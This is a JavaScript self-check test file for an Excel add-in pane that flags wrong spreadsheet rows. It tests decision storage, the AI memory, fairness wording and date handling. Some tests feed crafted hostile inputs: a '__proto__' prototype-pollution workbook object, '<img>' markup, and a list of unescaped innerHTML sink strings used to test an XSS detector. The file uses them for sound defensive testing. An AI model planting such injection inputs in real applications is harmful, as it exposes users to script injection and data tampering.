// Pane pure-logic check, no Office/fetch. Run: node frontend/selfcheck.js
import assert from "node:assert";
import { esc, asNumber, versionSaid } from "./utils/text.js";
import { cutNote, r1c1ToA1, tableFromGrid, isDateFormat, excelDate, rowFromAddress, colLetter, cellAt, sameRow, readAs, spots } from "./utils/sheet.js";
import * as fixFeature from "./features/fix.js";
import { guessesOf, formatOf, issuesOf, numberOf, recommendFix, typoKind, UNCLEAR, afterFix, withPast } from "./features/fix.js";
import { plainReason, summaryOf, legendOf, flaggedRows, fairnessNote, fairnessTests, listOrder, levelChange, asLastScan, lastScanSaid, doneOf, allClear, shareOf, checkedIn, otherTabSaid } from "./features/scan.js";
import { MEASURED, COLOR, OLD_COLOR } from "./constants/index.js";
import { oddLines, rulesLines } from "./features/ai.js";
import { read as readLimit } from "./pages/limits.js";
import { strengthHint, asStrength, levelAt, levelWord, KEY_WAIT } from "./pages/strength.js";
import { exactFixes, safeUndo } from "./features/autofix.js";
import { formatsOf } from "./services/excel.js";
import { questionOf, ASK_RIGHT } from "./features/ask.js";
import { readyFixes, readySaid, madeSaid, receiptRows, receiptRowOf, provenOn, setProven, RECEIPT, RECEIPT_HEAD } from "./features/ready.js";
import { readdirSync, readFileSync } from "node:fs";
import { inflateSync } from "node:zlib";
import { hash, rowHash, codes, codeAt, asBook, decide, PER_SHEET, SHEETS } from "./features/decisions.js";
import { WORKBOOK_KEYS } from "./features/forget.js";
import { asHighlights, KEPT, highlightWord } from "./features/highlight.js";
import * as K from "./constants/index.js";
import { remember, forget, recall, clearAll, pastFix, SAME_SLIP, MAX_KEPT, OFFERED } from "./features/memory.js";
import { historyOf, cellsSaid } from "./features/history.js";
import { measures, copiedTabs, copiedSaid, lastRowSaid } from "./features/tabs.js";
import { tablesFromGrid, sentOf, unreadSaid, errorsSaid, formatRuns, FORMAT_RUNS, asSheet, place, local, biggest, rowAt, areaOf, invalidIn, INVALID, bordersOf, totalColumns, finalRow } from "./utils/layout.js";
import { findingsAt, inRange, ignored, liveable, liveOn, soundOn, noteSaid, wrongAt, inList, checkedSaid, LIVE_ROWS, onRow, heldBack, ROW_KINDS, HOLD, reopens, leftAlone, NOT_AGAIN, checkOnOpen } from "./features/live.js";
import { stopWords, taughtSaid, stoppedOf } from "./features/learned.js";
import { kindsOf, kindLabel, listed, shownCount, MORE, SHOWN_MAX, KIND_MIN } from "./features/scan.js";
import { spaceParts, spaceNote } from "./components/fix-preview.js";
import { asLearned, learnIn, taught, learnedOf, stoppable, KIND_WORDS, ONE_CELL, PER_SHEET as LEARN_CAP, SENT, TEXT } from "./features/learned.js";
import { ruleOf, heldOf, asRules, keepIn, MAX as RULES_MAX, SHEETS as RULE_SHEETS, HEADER } from "./features/rules.js";

const file = (f) => readFileSync(new URL(f, import.meta.url), "utf8");
// a fresh in-memory localStorage for the tests that read it (Ask AI's memory, the live switches, the kept advice)
function fakeStorage() {
  const box = new Map();
  globalThis.localStorage = { getItem: (k) => box.get(k) ?? null, setItem: (k, v) => box.set(k, String(v)), removeItem: (k) => box.delete(k) };
  return box;
}

// Fixed / Dismissed are kept in the workbook under a code per row, so they outlive the pane (2026-10-20: a dismissed
// row came back flagged after a reload, an accepted fix vanished). Same values = same code, on any PC, every time.
assert.equal(hash("East,5"), hash("East,5"));
assert.notEqual(rowHash(["East", 5]), rowHash(["East", "5"]), "text typed in a number column is another row");
assert.notEqual(rowHash(["East", 5]), rowHash(["East", 6]));
assert.match(hash(""), /^[0-9a-z]{1,11}$/);
// two identical rows are two rows; a sort keeps every code (the k-th copy stays the k-th copy)
const hs = ["a", "b", "a", "c", "a"];
assert.deepEqual(codes(hs), ["a.0", "b.0", "a.1", "c.0", "a.2"]);
assert.deepEqual(codes(["c", "a", "a", "b", "a"]).sort(), codes(hs).sort());
assert.equal(codeAt(hs, 4, "a"), "a.2", "a row just fixed gets the code the next scan will give it");
assert.equal(codeAt(hs, 1, "a"), "a.1");
// the scan's dates are text: a fixed row read back from Excel must be read the same way to keep its code
assert.deepEqual(readAs([46028, 46028, "x"], [true, false, false]), ["2026-01-06", 46028, "x"]);
assert.deepEqual(tableFromGrid([["When", "N"], [46028, 1]], [["General", "General"], ["m/d/yyyy", "General"]], 0, 0).dates, [true, false]);
// AH-150: a column holds dates when most of its first non-empty cells wear a date format, never by row 2 alone: a sort
// that put a blank or a text there sent the whole column as serial numbers, and one date-formatted cell made a count dates
assert.deepEqual(tableFromGrid([["When", "N"], ["", 5], ["unknown", 6], [46028, 7], [46029, 8], [46030, 9]],
  [["General", "General"], ["General", "m/d/yyyy"], ["General", "0"], ["m/d/yyyy", "0"], ["m/d/yyyy", "0"], ["m/d/yyyy", "0"]], 0, 0).dates, [true, false]);
// a crafted workbook can put anything under the key: only codes and our two words survive, and "__proto__" is a sheet
const tampered = JSON.parse('{"__proto__": {"a1.0": "fixed"}, "S": {"a1.0": "dismissed", "b.0": "admin", "<img>": "fixed", "c.12": "fixed"}, "T": [1], "U": "x"}');
const book = asBook(tampered);
assert.deepEqual(Object.keys(book), ["__proto__", "S"]);
assert.deepEqual({ ...book.S }, { "a1.0": "dismissed", "c.12": "fixed" });
assert.equal(({}).polluted, undefined);
for (const junk of [null, "x", 5, [], [["S", {}]]]) assert.deepEqual(Object.keys(asBook(junk)), []);
// decide: set, replace (Accept after Dismiss), remove (Undo); newest last; capped per sheet and in sheets
let b = decide(asBook(null), "S", [["a.0", "dismissed"]]);
b = decide(b, "S", [["b.0", "fixed"]]);
b = decide(b, "S", [["a.0", null], ["a2.0", "fixed"]]);
assert.deepEqual({ ...b.S }, { "b.0": "fixed", "a2.0": "fixed" });
b = decide(b, "S", [["a2.0", null], ["a.0", "dismissed"]]);
assert.deepEqual({ ...b.S }, { "b.0": "fixed", "a.0": "dismissed" }, "Undo removes the fix and brings back the Dismiss");
b = decide(b, "S", [["b.0", null], ["a.0", null]]);
assert.deepEqual(Object.keys(b), [], "a sheet with no decisions left is dropped");
let many = decide(asBook(null), "S", Array.from({ length: PER_SHEET + 1 }, (_, k) => [`r${k}.0`, "fixed"]));
assert.equal(Object.keys(many.S).length, PER_SHEET);
assert.ok(!("r0.0" in many.S) && `r${PER_SHEET}.0` in many.S, "the oldest decision goes first");
for (let k = 0; k <= SHEETS; k++) many = decide(many, `Sheet${k}`, [["a.0", "dismissed"]]);
assert.equal(Object.keys(many).length, SHEETS);
assert.ok(!("S" in many), "the sheet decided on longest ago goes first");
// the list: flagged worst first, then rows fixed or dismissed before that are no longer flagged, in sheet order
assert.deepEqual(listOrder([{ severity: null }, { severity: "Low", magnitude: 1 }, { severity: null }, { severity: "High", magnitude: 0 }, { severity: "Noted" }],
  { 4: "fixed", 0: "dismissed", 1: "dismissed" }), [3, 1, 0, 4]);

// Ask AI's memory (AH-143): kept on this PC, newest first, only the flagged column's, Undo and Forget take it back out
{
  const box = fakeStorage();
  for (let k = 0; k < 25; k++) remember("Units", "Units weird limit is 90; this is 500 (likely 50)", 500 + k, 50);
  remember("Region", 'Region "east " looks like "East"', "east ", "East");
  assert.equal(recall(" units ").length, OFFERED, "a header matches case and space blind, and only 20 go to the engine");
  assert.deepEqual(recall("Units")[0], { h: "Units", k: "Units weird limit is 90; this is 500 (likely 50)", o: "524", n: "50" }, "newest first");
  assert.deepEqual(recall("Region"), [{ h: "Region", k: 'Region "east " looks like "East"', o: "east", n: "East" }]);
  assert.deepEqual(recall("Price"), [], "no fix of this column: nothing");
  forget("Units", 524, 50);
  assert.equal(recall("Units")[0].o, "523", "Undo takes its own fix back out");
  forget("Region", 523, 50);
  assert.equal(recall("Units")[0].o, "523", "never another column's");
  forget(null, 523, 50);
  assert.equal(recall("Units")[0].o, "522", "AH-218: an Undo from Changes Arcas made, which knows no header, takes the newest fix of those values");
  remember("x".repeat(99), "y".repeat(999), "z".repeat(999), "\n".repeat(9) + "w".repeat(999));
  assert.ok(Object.values(recall("x".repeat(99))[0]).every((v) => v.length <= 60), "a long value is cut to what the engine takes");
  for (let k = 0; k < MAX_KEPT + 5; k++) remember("Units", "fix", k, k);
  assert.equal(JSON.parse(box.get(K.MEMORY_KEY)).length, MAX_KEPT, "at most 200 kept, the oldest go first");
  box.set(K.MEMORY_KEY, '[{"h": "Units", "k": "<img>", "o": 1}, "x", null, {"h":"Units","k":"fix","o":"1","n":"2","x":"3"}]');
  assert.deepEqual(recall("Units"), [{ h: "Units", k: "fix", o: "1", n: "2" }], "only whole entries survive what another page wrote, and only their fields");
  clearAll();
  assert.ok(!box.has(K.MEMORY_KEY) && recall("Units").length === 0, "Forget what the AI learned forgets all of it");
  globalThis.localStorage = { getItem() { throw new Error("off"); }, setItem() { throw new Error("off"); }, removeItem() { throw new Error("off"); } };
  remember("Units", "fix", 1, 2); clearAll(); assert.deepEqual(recall("Units"), [], "no storage: nothing kept, nothing thrown");
  delete globalThis.localStorage;
}

// A DOM0 handler that returns false cancels its event: `$("fix-intent").onkeydown = (e) => e.key === "Enter" && e.ctrlKey
// && askFix()` returned false for every key but Ctrl+Enter, so no character ever reached the Ask AI box (2026-10-20).
// Key, pointer and input handlers go through addEventListener with an explicit preventDefault, and no other DOM0
// handler may be a bare `a && b()` / `a || b()` whose value can be false.
const panes = readdirSync(new URL(".", import.meta.url), { recursive: true }).filter((f) => f.endsWith(".js") && f !== "selfcheck.js");
const paneSrc = panes.map((f) => [f, file(f)]);
for (const [f, src] of paneSrc) {
  const cancels = /\.on(?:key|pointer|mouse|touch|wheel|input|beforeinput|submit|contextmenu|drag|drop|paste|cut|copy)[a-z]*\s*=(?!=)/.exec(src);
  assert.ok(!cancels, `${f}: "${cancels?.[0]}" - use addEventListener and call preventDefault yourself`);
  const falsy = /\.on[a-z]+\s*=\s*(?:async\s*)?(?:\([^)]*\)|\w+)\s*=>\s*(?!\{)[^\n;]*(?:&&|\|\|)/.exec(src);
  assert.ok(!falsy, `${f}: "${falsy?.[0]}" can return false, which cancels the event - give it a { body }`);
  // Excel refuses Excel.run while the user is typing in a cell: one left unawaited, unreturned and uncaught was an
  // unhandled rejection when the pane opened mid-edit (AH-58)
  for (const m of src.matchAll(/(\b(?:await|return)\s+)?Excel\.run\(/g)) {
    if (m[1]) continue;
    let depth = 0, k = m.index + m[0].length - 1;
    do depth += { "(": 1, ")": -1 }[src[k]] || 0; while (depth && ++k < src.length);
    assert.match(src.slice(k + 1), /^\s*\.catch\(/, `${f}: an Excel.run that is not awaited, returned or caught (line ${src.slice(0, m.index).split("\n").length})`);
  }
}

// every value written into HTML goes through esc() (a number through asNumber()), not only the ones that look like they
// come from the sheet: a row's "done" word and its severity were the last two left bare (AH-87 audit)
// "${esc(a) + cell}" started with esc( and still passed, and "<b>" + cell + "</b>" was never looked at (AH-284)
const wholeCall = (v) => {
  const m = /^\s*(?:esc|asNumber)\(/.exec(v);
  if (!m) return false;
  let depth = 1, i = m[0].length;
  for (; i < v.length && depth; i++) depth += { "(": 1, ")": -1 }[v[i]] || 0;
  return !depth && !v.slice(i).trim();
};
// a sink's value is read as pieces joined by +, each one a markup string, a template whose every ${} is one whole call,
// one whole call, or a list's .map of such a template joined with "" (profile.js); a bare name or any other expression
// is refused, so "${cell}", "<b>" + cell and innerHTML = cell all fail (AH-284 review)
const split = (s, sep, end) => {
  const out = [""];
  let depth = 0, q = "";
  for (const c of s) {
    if (q) { if (c === q) q = ""; }
    else if ("\"'`".includes(c)) q = c;
    else if ("([{".includes(c)) depth++;
    else if (")]}".includes(c) && !depth--) break;
    else if (c === end && !depth) break;
    else if (c === sep && !depth) { out.push(""); continue; }
    out[out.length - 1] += c;
  }
  return out.map((x) => x.trim());
};
const markup = (p) => /^(?:"[^"\n]*"|'[^'\n]*')$/.test(p) ||
  /^`[^`]*`$/.test(p) && [...p.matchAll(/\$\{([^}]*)\}/g)].every(([, v]) => wholeCall(v));
const piece = (p) => markup(p) || wholeCall(p) || markup(/^[\w.]+\.map\(\(\w+\) => (`[^`]*`)\)\.join\(""\)$/.exec(p)?.[1] ?? "");
const unescapedHtml = (src) => {
  const bad = [];
  for (const m of src.matchAll(/\.(?:inner|outer)HTML\s*\+?=(?!=)/g))
    bad.push(...split(src.slice(m.index + m[0].length), "+", ";").filter((p) => !piece(p)));
  for (const m of src.matchAll(/insertAdjacentHTML\(/g))
    bad.push(...split(split(src.slice(m.index + m[0].length), ",")[1] ?? "?", "+").filter((p) => !piece(p)));
  return bad;
};
for (const [f, src] of paneSrc) assert.deepEqual(unescapedHtml(src), [], `${f}: a value reaches HTML without esc()`);
for (const bad of [
  "el.innerHTML += `<b>${cell}</b>`;",
  "el.outerHTML = `<b>${esc(cell)}</b>${cell}`;",
  'el.insertAdjacentHTML("beforeend", `<b>${cell}</b>`);',
  "el.innerHTML = `<b>${esc(a) + cell}</b>`;",
  'el.innerHTML = "<b>" + cell;',
  'el.innerHTML = cell + "<b>";',
  "el.innerHTML = cell;",
  "el.innerHTML = `${cell}`;",
  "el.innerHTML = `<b>` + cell;",
  'el.innerHTML = "<b>" + esc(a) + cell;',
  'el.insertAdjacentHTML("beforeend", cell);',
  "el.innerHTML = list.map((x) => `<p>${x}</p>`).join(\"\");",
]) assert.ok(unescapedHtml(bad).length, `refused: ${bad}`);
for (const good of [
  "el.innerHTML = `<b>${esc(a)}</b>${asNumber(n)}`;",
  'el.innerHTML = "<b>" + esc(cell) + "</b>" + `<i>${esc(f(a, (b)))}</i>`;',
  'el.innerHTML = "";',
  "el.innerHTML = '<div class=\"x\">a + b; c</div>';",
  "el.innerHTML = list.map((x) => `<p>${esc(x)}</p>`).join(\"\");",
  'el.insertAdjacentHTML("beforeend", esc(cell));',
]) assert.deepEqual(unescapedHtml(good), [], `allowed: ${good}`);

// every inline <svg> is either a picture with a name (role="img" and a label) or hidden from screen readers
// (aria-hidden="true", focusable="false" for old Edge): unnamed, a screen reader reads out "image" or its path data (AH-87)
for (const dir of ["./", "../site/"]) {
  for (const f of readdirSync(new URL(dir, import.meta.url)).filter((f) => f.endsWith(".html"))) {
    const src = file(dir + f);
    for (const [tag] of src.matchAll(/<svg\b[^>]*>/g)) {
      const hidden = /\saria-hidden="true"/.test(tag), named = /\srole="img"/.test(tag) && /\saria-label(?:ledby)?="[^"]+"/.test(tag);
      assert.ok(hidden || named, `${dir}${f}: ${tag.slice(0, 80)} is neither aria-hidden="true" nor role="img" with a label`);
    }
  }
}

// the font ships in the pane (and so in the exe, which bundles frontend/ whole): the SIL Open Font License asks that its
// text go with it (AH-87: only the website's copy had it)
for (const font of readdirSync(new URL("assets/", import.meta.url)).filter((f) => f.endsWith(".woff2")))
  assert.ok(font === "plus-jakarta-sans.woff2" && file("assets/OFL-PlusJakartaSans.txt").includes("SIL Open Font License, Version 1.1"),
    `assets/${font} ships without its licence text`);

// "Forget what this workbook saved" forgets every key the pane saves in a workbook: a key added later and left off its
// list would stay in people's files after they asked for it to go (AH-87)
{
  const saved = new Set();
  for (const [f, src] of paneSrc) {
    for (const [, k] of src.matchAll(/settings(?:\(\))?\.set\(\s*([^,]+?)\s*,/g)) saved.add(/^["']/.test(k) ? k.slice(1, -1) : K[k]);
  }
  assert.deepEqual([...saved].sort(), WORKBOOK_KEYS.map(([k]) => k).sort(), "the keys the pane saves in a workbook and the ones Forget removes differ");
}

// fairness line: protected columns named; a real gap spelled out; nothing at all without a protected column. In plain
// words since AH-149 ("protected", "outcomes" and "even across their groups" lost a reader with no statistics)
const FAIR = "To be fair to people, Arcas never uses ";
assert.equal(fairnessNote({ protected: {}, tests: [] }), "");
assert.equal(fairnessNote(undefined), "");
// with no gap, the line names only the checks that ran (AH-17: "Flags, blanks and outcomes are even" on a sheet that ran
// one flag-rate check), says which ones too few rows could prove, and never calls an empty report even
const even = (measure) => ({ verdict: "even", text: "x", measure });
assert.equal(fairnessNote({ protected: { Age: "demographic", Location: "location" }, tests: [even("flag"), even("missing"), even("outcome")] }),
  `${FAIR}Age or Location to pick which rows look wrong. Flagged rows, blank cells and yes/no answers come out about the same in each group.`);
assert.equal(fairnessNote({ protected: { Region: "location" }, tests: [even("flag"), even("flag")] }),
  `${FAIR}Region to pick which rows look wrong. Flagged rows come out about the same in each group.`);
assert.equal(fairnessNote({ protected: { Sex: "demographic" }, tests: [even("outcome"), { verdict: "unclear", measure: "flag",
  text: "Sex: rows flagged differs across groups (1% to 9%), but there are not enough rows to tell whether that is a real gap" }] }),
  `${FAIR}Sex to pick which rows look wrong. Yes/no answers come out about the same in each group. Not enough rows to tell: ` +
  "Sex: rows flagged differs across groups (1% to 9%), but there are not enough rows to tell whether that is a real gap.");
assert.equal(fairnessNote({ protected: { Sex: "demographic" }, tests: [] }),
  `${FAIR}Sex to pick which rows look wrong. Nothing to compare: no group of 20 rows or more has flagged rows, blank cells or yes/no answers.`);
assert.equal(fairnessNote({ protected: { Location: "location" }, tests: [{ verdict: "gap", text: "Location Phoenix: 60% blank Income vs 3% for Chicago - a real gap, check why" }] }),
  `${FAIR}Location to pick which rows look wrong. Groups that differ: Location Phoenix: 60% blank Income vs 3% for Chicago - a real gap, check why.`);
// a gap the engine has measured public context for: the gap first, then its context sentence, once per sentence
const ctx = "For comparison, in public US census data 30.4% of men and 10.9% of women earn over 50K.";
assert.equal(fairnessNote({ protected: { sex: "demographic" }, tests: [
  { verdict: "gap", text: "sex Male: 30% income >50K vs 11% for Female - a real gap, check why", context: ctx, groups: { a: [9, 0.3], b: [9, 0.1] } },
  { verdict: "gap", text: "sex Female: 8% missing occupation vs 5% for Male - a real gap, check why", context: ctx, groups: { a: [9, 0.08], b: [9, 0.05] } },
  { verdict: "even", text: "x", context: "never shown for an even test" }] }),
  `${FAIR}sex to pick which rows look wrong. Groups that differ: sex Male: 30% income >50K vs 11% for Female - a real gap, check why; ` +
  `sex Female: 8% missing occupation vs 5% for Male - a real gap, check why. ${ctx}`);
// many gaps (census: 15): the 3 widest in the line, the rest in the list; the list puts gaps first, widest first
const gap = (w, text) => ({ verdict: "gap", text, groups: { a: [50, 0.5 + w], b: [50, 0.5] } });
const census = { protected: { sex: "demographic" }, tests: [{ verdict: "even", text: "e", groups: { a: [9, 0.9], b: [9, 0] } }, gap(0.1, "g1"), gap(0.4, "g4"), gap(0.2, "g2"), gap(0.3, "g3")] };
assert.equal(fairnessNote(census), `${FAIR}sex to pick which rows look wrong. Groups that differ: g4; g3; g2, and 1 more under "All fairness checks".`);
assert.deepEqual(fairnessTests(census).map((t) => t.text), ["g4", "g3", "g2", "g1", "e"]);
assert.deepEqual(fairnessTests(undefined), []);

// summary: "Noted" (inside the usual range) is fine, not a problem
assert.equal(summaryOf([{ severity: null }, { severity: "Noted" }, { severity: null }]), "No problems found in 3 rows.");
assert.equal(summaryOf([{ severity: "High" }, { severity: "Low" }, ...Array(1998).fill({ severity: null })]), "1 of 2,000 rows look wrong. 1 more is worth a quick check.");
assert.equal(summaryOf([{ severity: "Low" }, { severity: "Low" }]), "Nothing clearly wrong in 2 rows. 2 are worth a quick check.");
// AH-170: a sheet of one row is said in the singular ("No problems found in 1 rows." was said), as lastScanSaid does
assert.equal(summaryOf([{ severity: null }]), "No problems found in 1 row.");
assert.equal(summaryOf([{ severity: "Medium" }]), "1 of 1 row looks wrong.");
assert.equal(summaryOf([{ severity: "Low" }]), "Nothing clearly wrong in 1 row. 1 is worth a quick check.");
assert.equal(summaryOf([{ severity: "High" }, { severity: null }]), "1 of 2 rows look wrong.");
// AH-170: Check words says each odd word once, in its column, with how many rows and the first few: one word in 100
// cells gave 100 identical lines (the pane 9,700 px tall at 320 px). At most CAP (50) lines, then one line for the rest
{
  const odd = [5, 2, 95].map((row) => ({ row, col: 1, value: "Paris", why: "a city" })).concat([{ row: 7, col: 1, value: "Lyon", why: "<b>a city</b>" }]);
  assert.deepEqual(oddLines(odd, ["When", "Region"], 0, 0), ['Column B (Region): "Paris" in 3 rows (4, 7 and 97). The AI says: a city', 'Row 9, column B (Region): "Lyon". The AI says: <b>a city</b>']);
  const many = Array.from({ length: 100 }, (_, k) => ({ row: 99 - k, col: 0, value: "Central", why: "x" }));
  assert.equal(oddLines(many, [""], 4, 2)[0], 'Column C: "Central" in 100 rows (6, 7, 8 and 97 more). The AI says: x', "rows in sheet order, a blank header left out");
  const words = Array.from({ length: 60 }, (_, k) => ({ row: k, col: 0, value: `w${k}`, why: "x" }));
  const lines = oddLines(words, ["Item"], 0, 0);
  assert.equal(lines.length, K.CAP + 1);
  assert.equal(lines.at(-1), "+ 10 more words the AI found out of place.");
  assert.equal(oddLines(Array.from({ length: K.CAP }, (_, k) => ({ row: k, col: 0, value: `w${k}`, why: "x" })), ["Item"], 0, 0).length, K.CAP, "exactly CAP lines need no more line");
}
// AH-202: Check subject rules says each rule once (true on all rows, on most with the rows against it after it, did not
// hold, too few rows) with the AI's why, each row by its sheet row and its cells' letters and the sheet's own headers
{
  const r = (said, held, total, holds, why = "x") => ({ said, held, total, holds, why });
  const out = { sent: 3, headers: 4, rules: [r("Net = Debit − Credit", 29, 30, true, "<b>double entry</b>"), r("A is at most B", 30, 30, true),
    r("C = A × B", 20, 30, false), r("D is 0 where E is after F", 6, 6, false)],
  rows: [{ row: 7, cells: [3], reason: "Net 5 is not Debit − Credit (4): …", rule: 0 }, { row: 9, cells: [1, 0], reason: "B …", rule: 0 }] };
  assert.deepEqual(rulesLines(out, ["Debit", "Units", "Units", "Net"], 2, 1), [
    "Only the first 3 of 4 column headers were sent.",
    "True on 29 of 30 rows: Net = Debit − Credit. The AI says: <b>double entry</b>",
    "Row 11, column E (Net): Net 5 is not Debit − Credit (4): …",
    "Row 13, columns C (Units) and B (Debit): B …",
    "True on all 30 rows: A is at most B. The AI says: x",
    "Did not hold, so nothing was flagged: C = A × B (true on 20 of 30 rows). The AI says: x",
    "Too few rows to check: D is 0 where E is after F (6 rows). The AI says: x"]);
  assert.deepEqual(rulesLines({ sent: 0, headers: 0, rules: [], rows: [] }, ["A"], 0, 0), ["The AI found no rules to check in your headers."]);
  const many = { sent: 1, headers: 1, rules: [r("A = B + C", 900, 1000, true)], rows: Array.from({ length: 60 }, (_, k) => ({ row: k, cells: [0], reason: "x", rule: 0 })) };
  const lines = rulesLines(many, ["A"], 0, 0);
  assert.equal(lines.length, K.CAP + 1);
  assert.equal(lines.at(-1), "+ 11 more lines.");
  assert.equal(rulesLines({ ...many, rows: many.rows.slice(0, K.CAP - 1) }, ["A"], 0, 0).length, K.CAP, "exactly CAP lines need no more line");
}
// AH-170: a limit box's text: empty is no limit, a number is the limit, anything else is refused (a number box dropped
// letters and read empty, so the limit was taken off without a word)
assert.deepEqual(["", "  ", " -10 ", "1e3", "0.5", "abc", "12abc", "1,000", "-"].map((value) => readLimit({ value })), [null, null, -10, 1000, 0.5, NaN, NaN, NaN, NaN]);
// AH-166: the legend only when the list holds 2+ severities: one severity alone repeated the summary ("5 of 300 rows look
// wrong." over "Probably wrong: 5"). Worst first, each with its count
assert.deepEqual(legendOf([{ severity: "Medium" }, { severity: "Medium" }, { severity: null }]), []);
assert.deepEqual(legendOf([{ severity: "Low" }, { severity: "High" }, { severity: "Low" }, { severity: "Noted" }]), [["High", 1], ["Low", 2]]);
assert.deepEqual(legendOf([]), []);
// AH-242: a row the user dismissed said it looks right, so the summary and legend leave it out (a fixed one that still
// looks wrong stays counted: the checker disagrees)
const dj = [{ severity: "High" }, { severity: "Low" }, { severity: "Medium" }, { severity: null }];
assert.equal(summaryOf(dj, { 0: "dismissed" }), "1 of 4 rows look wrong. 1 more is worth a quick check.");
assert.equal(summaryOf(dj, { 0: "dismissed", 2: "dismissed" }), "Nothing clearly wrong in 4 rows. 1 is worth a quick check.");
assert.equal(summaryOf(dj, { 0: "fixed" }), summaryOf(dj), "a fix that still looks wrong stays counted");
assert.equal(summaryOf([{ severity: "High" }, { severity: null }], { 0: "dismissed" }), "No problems found in 2 rows.");
assert.deepEqual(legendOf(dj, { 0: "dismissed", 2: "dismissed" }), []);
assert.deepEqual(legendOf(dj, { 0: "dismissed" }), [["Medium", 1], ["Low", 1]]);
// AH-171: a finish line under the card after each decision, counting the list's rows (the same rows "Rows to check (1 of 5
// done)" counts): silent before the first, and again once an Undo takes the last one back; a row decided but not listed
// is not counted
assert.equal(doneOf([3, 1, 0, 4, 2], {}), "");
assert.equal(doneOf([3, 1, 0, 4, 2], { 1: "fixed" }), "1 of 5 rows done.");
assert.equal(doneOf([3, 1, 0, 4, 2], { 1: "fixed", 4: "dismissed", 9: "fixed" }), "2 of 5 rows done.");
assert.equal(allClear([3, 1, 0, 4, 2], { 0: "fixed", 1: "fixed", 2: "dismissed", 3: "fixed", 4: "dismissed" }), "All clear: 3 fixed, 2 kept as they are.");
assert.equal(doneOf([3, 1, 0, 4, 2], { 0: "fixed", 1: "fixed", 2: "dismissed", 3: "fixed", 4: "dismissed" }), "", "AH-248 trim: the foot bar never repeats the All clear the summary says");
assert.equal(allClear([7], { 7: "dismissed" }), "All clear: 1 kept as it is.", "AH-248: one row, said in the singular");
assert.equal(allClear([7], { 7: "fixed" }), "All clear: 1 fixed.");
assert.equal(allClear([3, 1, 0], { 3: "fixed", 1: "dismissed" }), "", "AH-248: one row short of done is not All clear");
assert.equal(allClear([], {}), "", "an empty list has nothing to finish");
assert.equal(allClear([3, 1], { 3: "fixed", 1: "fixed" }), "All clear: 2 fixed.", "AH-248: a zero part is left out");
assert.equal(allClear([3, 1], { 3: "dismissed", 1: "dismissed" }), "All clear: 2 kept as they are.");
assert.equal(allClear(Array.from({ length: 1200 }, (_, i) => i), Object.fromEntries(Array.from({ length: 1200 }, (_, i) => [i, i < 1000 ? "fixed" : "dismissed"]))), "All clear: 1,000 fixed, 200 kept as they are.", "AH-248: big counts keep their comma");
{ const decided = { 1: "fixed", 4: "dismissed" }; delete decided[1]; assert.equal(doneOf([3, 1, 0, 4, 2], decided), "1 of 5 rows done.", "after an Undo"); delete decided[4]; assert.equal(doneOf([3, 1, 0, 4, 2], decided), ""); }
// AH-184: the finish line drawn as well as said: the share of the same rows, as wide as the gold line over the foot bar
assert.equal(shareOf([3, 1, 0, 4, 2], {}), 0);
assert.equal(shareOf([3, 1, 0, 4, 2], { 1: "fixed", 4: "dismissed", 9: "fixed" }), 0.4);
assert.equal(shareOf([7], { 7: "dismissed" }), 1);
assert.equal(shareOf([], {}), 0, "an empty list draws no line");
// AH-157: a reopened workbook says its last check at once, from numbers only (never a value or a reason). A crafted
// workbook can carry anything under the key: only a sheet name and whole numbers survive
{
  const at = Date.UTC(2026, 10, 9, 12), now = Date.UTC(2026, 10, 10, 12);
  const rec = { sheet: "Sales", at, level: 5, rows: 300, high: 2, medium: 10, low: 4 };
  assert.deepEqual(asLastScan({ ...rec, cells: ["x"], reason: "y" }), rec, "only the numbers are kept");
  for (const junk of [null, "x", 5, [], { ...rec, rows: -1 }, { ...rec, high: 1.5 }, { ...rec, sheet: 7 }, { ...rec, at: "today" }, { ...rec, level: "5" }])
    assert.equal(asLastScan(junk), null, JSON.stringify(junk));
  assert.equal(asLastScan({ ...rec, sheet: "x".repeat(99) }).sheet.length, 31);
  assert.equal(lastScanSaid(rec, now), "Last check on Sales, 9 Nov: 12 of 300 rows looked wrong and 4 more were worth a quick check.");
  assert.equal(lastScanSaid({ ...rec, high: 0, medium: 1, low: 0 }, now), "Last check on Sales, 9 Nov: 1 of 300 rows looked wrong.");
  assert.equal(lastScanSaid({ ...rec, high: 0, medium: 0, low: 1 }, now), "Last check on Sales, 9 Nov: 1 of 300 rows was worth a quick check.");
  assert.equal(lastScanSaid({ ...rec, rows: 1, high: 0, medium: 0, low: 0 }, Date.UTC(2027, 0, 2)), "Last check on Sales, 9 Nov 2026: no problems found in 1 row.");
  assert.equal(lastScanSaid(null), "");
}
assert.deepEqual(flaggedRows([{ severity: "Low", magnitude: 99 }, { severity: "Medium", magnitude: 1 }, { severity: "High", magnitude: 0 }]).map((r) => r.i), [2, 1, 0], "surest first, not biggest");

assert.equal(excelDate(45658), "2025-01-01");
assert.equal(excelDate(46028), "2026-01-06"); // first OrderDate of the Contextures practice sheet
assert.equal(excelDate(45658.5), "2025-01-01 12:00:00"); // a time of day is kept: two trips on one day are not duplicates
for (const f of ["m/d/yyyy", "yyyy-mm-dd", "[$-409]mmmm d, yyyy", "d-mmm"]) assert.ok(isDateFormat(f), f);
for (const f of ["General", "0.00", "$#,##0.00", "[Red]0.00", '0 "days"']) assert.ok(!isDateFormat(f), f);

// clicked cell -> data row (header in sheet row 1 -> startRow 0; first data row is sheet row 2 = index 0)
assert.equal(rowFromAddress("C2", 0), 0);
assert.equal(rowFromAddress("B7:D7", 0), 5, "several cells of one row");
assert.equal(rowFromAddress("C3:C40", 0), null, "dragging down a column is not a row click");
assert.equal(rowFromAddress("'My Sheet'!$C$7", 0), 5);
assert.equal(rowFromAddress("7:7", 0), 5, "whole row selected");
assert.equal(rowFromAddress("C8", 3), 3, "data starting lower down");
assert.equal(rowFromAddress("C1", 0), null, "header row");
assert.equal(rowFromAddress("B:B", 0), null, "whole column");

assert.deepEqual([0, 25, 26, 27, 701, 702].map(colLetter), ["A", "Z", "AA", "AB", "ZZ", "AAA"]);
for (const n of [0, 25, 26, 701, 702]) assert.deepEqual(cellAt(colLetter(n) + "12"), { col: n, row: 12 }, "cellAt undoes colLetter");
assert.equal(cellAt("=A1"), null);

// the row Excel holds now vs the row the scan read: a date comes back as a serial, floats may wobble; any edit fails
assert.ok(sameRow([46028, "East", 40, 0.1 + 0.2], ["2026-01-06", "East", 40, 0.3]));
assert.ok(!sameRow([46028, "East", 41, 0.3], ["2026-01-06", "East", 40, 0.3]), "an edited cell");
assert.ok(!sameRow([46029, "East", 40, 0.3], ["2026-01-06", "East", 40, 0.3]), "a different row slid in (sorted / inserted)");
